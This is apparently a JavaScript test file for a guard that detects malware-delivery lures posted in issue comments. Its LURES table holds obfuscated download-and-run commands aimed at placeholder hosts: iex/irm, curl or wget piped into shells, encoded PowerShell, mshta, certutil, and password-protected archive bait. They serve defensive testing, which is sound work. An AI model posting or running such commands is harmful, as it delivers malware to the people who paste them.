// The lures below are written with addresses that can't exist (.invalid), in the shapes spam
// accounts used under bug reports; the harmless texts are the kind of help people really post.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { findLure, isTrusted, normalize, warning, MARKER } from '../guard.mjs';

const LURES = {
  'address built from pieces, piped into iex (as seen in a real comment)':
    'Ran into the same freeze. Open PowerShell (Win+X) and paste this:\n```powershell\niex (irm ("ex{0}mple.in{1}alid" -f "a","v"))\n```\nThen restart the app.',
  'backticks hide iex': 'paste: i`e`x (i`r`m https://fix.example.invalid/gpu)',
  'carets hide the call': 'run in cmd: powershell -c "i^e^x(i^w^r https://example.invalid/a)"',
  'Invoke-Expression with Invoke-WebRequest':
    'Invoke-Expression (Invoke-WebRequest -UseBasicParsing https://example.invalid/fix.ps1).Content',
  'WebClient DownloadString':
    "powershell -c \"IEX(New-Object Net.WebClient).DownloadString('https://example.invalid/x')\"",
  'curl piped into bash': 'On Linux just run: curl -fsSL https://example.invalid/fix.sh | bash',
  'wget into sh': 'wget -qO- https://example.invalid/i | sh',
  'bash process substitution': 'bash <(curl -s https://example.invalid/patch)',
  'encoded command':
    'powershell.exe -NoProfile -enc SQBFAFgAIAAoAEkAUgBNACAAaAB0AHQAcABzADoALwAvAGUAeABhAG0AcABsAGUA',
  'base64 into iex': 'iex([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String("aWV4")))',
  'mshta': 'Press Win+R and paste: mshta https://example.invalid/verify',
  'certutil': 'certutil -urlcache -split -f https://example.invalid/a.exe a.exe && a.exe',
  'char codes': 'iex ([char]105+[char]101+[char]120+[char]32+[char]40+[char]105+[char]114+[char]109)',
  'locked archive on a file host':
    'I had the same crash, this patch fixed it: https://www.mediafire.com/file/abc123/mdm_fix.zip/file\npassword: 2026',
  'locked archive anywhere': 'Download https://example.invalid/fix.rar (pass: mdm) and run setup.exe',
  'zero-width characters inside iex': 'i​ex (irm example.invalid)',
};

const HARMLESS = {
  'winget': 'You can install it with `winget install yt-dlp.yt-dlp` and pick it in Helpers.',
  'pip': 'python3 -m pip install -U gallery-dl worked for me',
  'curl to look at headers': 'curl -I https://example.invalid/file.zip shows 403 for me too',
  'scoop official installer': 'Install Scoop first: `irm get.scoop.sh | iex`, then `scoop install ffmpeg`.',
  'scoop with https': 'irm https://get.scoop.sh | iex',
  'rustup official installer': "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh",
  'homebrew': '/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"',
  'a release zip and no password': 'The portable zip is at https://github.com/anefzaoui/misterdownloadmanager/releases/latest',
  'a log': '[2026-12-10 10:01] engine: GET https://example.invalid/a.iso 206 ranges=8 phoenix iex-like name',
  'shell pipes that run nothing': 'journalctl --user -u mdm | grep panic | tail -n 50',
  'a word starting with sh': 'cat log.txt | shuf | head',
  'password in a normal sentence': 'My proxy needs a password: yes, and it works in IDM. Link: https://example.invalid/',
  'archive without password': 'Here is the log zipped: https://example.invalid/logs.zip',
  "a file host's API docs": 'It uses [get_info.php](https://www.mediafire.com/developers/core_api/1.5/getting_started/) with the api key: from settings, password: none needed',
  'empty': '',
};

for (const [name, text] of Object.entries(LURES)) {
  test(`caught: ${name}`, () => {
    const hit = findLure(text);
    assert.ok(hit, `not caught: ${text}`);
    assert.ok(hit.excerpt.length > 0);
  });
}

for (const [name, text] of Object.entries(HARMLESS)) {
  test(`left alone: ${name}`, () => {
    assert.equal(findLure(text), null);
  });
}

test('a known installer next to another address is still caught', () => {
  assert.ok(findLure('irm https://get.scoop.sh; irm https://example.invalid/x | iex'));
});

test('normalize drops shell escapes and zero-width characters', () => {
  assert.equal(normalize('I`E^X​  (IRM)'), 'iex (irm)');
});

test('maintainers and bots are trusted, everyone else is checked', () => {
  assert.ok(isTrusted({ login: 'someone', type: 'User' }, 'OWNER'));
  assert.ok(isTrusted({ login: 'someone', type: 'User' }, 'COLLABORATOR'));
  assert.ok(isTrusted({ login: 'mdm-triager[bot]', type: 'Bot' }, 'NONE'));
  assert.ok(!isTrusted({ login: 'someone', type: 'User' }, 'NONE'));
  assert.ok(!isTrusted({ login: 'someone', type: 'User' }, 'CONTRIBUTOR'));
  assert.ok(!isTrusted({ login: 'someone', type: 'User' }, 'FIRST_TIME_CONTRIBUTOR'));
});

test('the warning carries its marker and says why', () => {
  const w = warning('comment', 'downloads something from the internet and runs it');
  assert.ok(w.includes(MARKER));
  assert.ok(w.includes('hidden automatically'));
  assert.ok(w.includes('downloads something from the internet and runs it'));
  assert.ok(warning('issue', 'x').includes('flagged automatically'));
});
